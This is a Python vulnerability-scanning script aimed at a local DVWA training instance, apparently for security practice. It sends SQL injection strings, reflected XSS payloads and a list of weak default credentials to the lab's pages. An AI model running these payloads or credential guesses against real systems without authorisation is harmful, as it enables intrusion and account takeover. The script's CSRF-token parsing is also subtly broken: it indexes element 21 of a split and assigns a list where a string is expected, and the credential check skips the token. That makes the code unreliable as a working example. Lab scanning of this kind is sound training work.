import requests
from bs4 import BeautifulSoup

# Change these URLs to match your local setup for DVWA or Juice Shop
BASE_URL = "http://localhost/dvwa/"
LOGIN_URL = BASE_URL + "login.php"
SQLI_URL = BASE_URL + "vulnerabilities/sqli/"
XSS_URL = BASE_URL + "vulnerabilities/xss_r/"

USERNAME = "admin"
PASSWORD = "password"

def login():
    session = requests.Session()
    r = session.get(LOGIN_URL)
    if "user_token' value='" in r.text:
        token = r.text.split("user_token' value='")[21].split("'")
    else:
        token = ""
    payload = {
        "username": USERNAME,
        "password": PASSWORD,
        "Login": "Login",
        "user_token": token
    }
    resp = session.post(LOGIN_URL, data=payload)
    return session

def scan_sql_injection(session):
    print("\n[+] Scanning for SQL Injection...")
    payloads = ["1' OR '1'='1", "admin'--", "' OR '1'='1' --"]
    found = False
    for p in payloads:
        params = {"id": p, "Submit": "Submit"}
        r = session.get(SQLI_URL, params=params)
        if "You have an error in your SQL syntax" in r.text or "admin" in r.text:
            print(f"[!] SQL Injection Vulnerable - Payload: {p}")
            found = True
    if not found:
        print("[-] No SQL Injection detected.")

def scan_xss(session):
    print("\n[+] Scanning for XSS...")
    payloads = [
        "<script>alert('XSS')</script>",
        "\"><svg/onload=alert(1)>",
        "<img src=x onerror=alert(1)>"
    ]
    found = False
    for payload in payloads:
        params = {"name": payload, "Submit": "Submit"}
        r = session.get(XSS_URL, params=params)
        if payload in r.text:
            print(f"[!] Reflected XSS Vulnerability Detected with payload: {payload}")
            found = True
    if not found:
        print("[-] No XSS vulnerability detected.")

def scan_login_flows():
    print("\n[+] Scanning for weak login credentials...")
    weak_creds = [
        ("admin", "password"),
        ("test", "test"),
        ("guest", "123456")
    ]
    found = False
    for username, password in weak_creds:
        payload = {
            "username": username,
            "password": password,
            "Login": "Login"
        }
        r = requests.post(LOGIN_URL, data=payload)
        if "Welcome to Damn Vulnerable Web Application" in r.text:
            print(f"[!] Weak login credentials accepted: {username}:{password}")
            found = True
    if not found:
        print("[-] No insecure login flows detected.")

if __name__ == "__main__":
    session = login()
    scan_sql_injection(session)
    scan_xss(session)
    scan_login_flows()
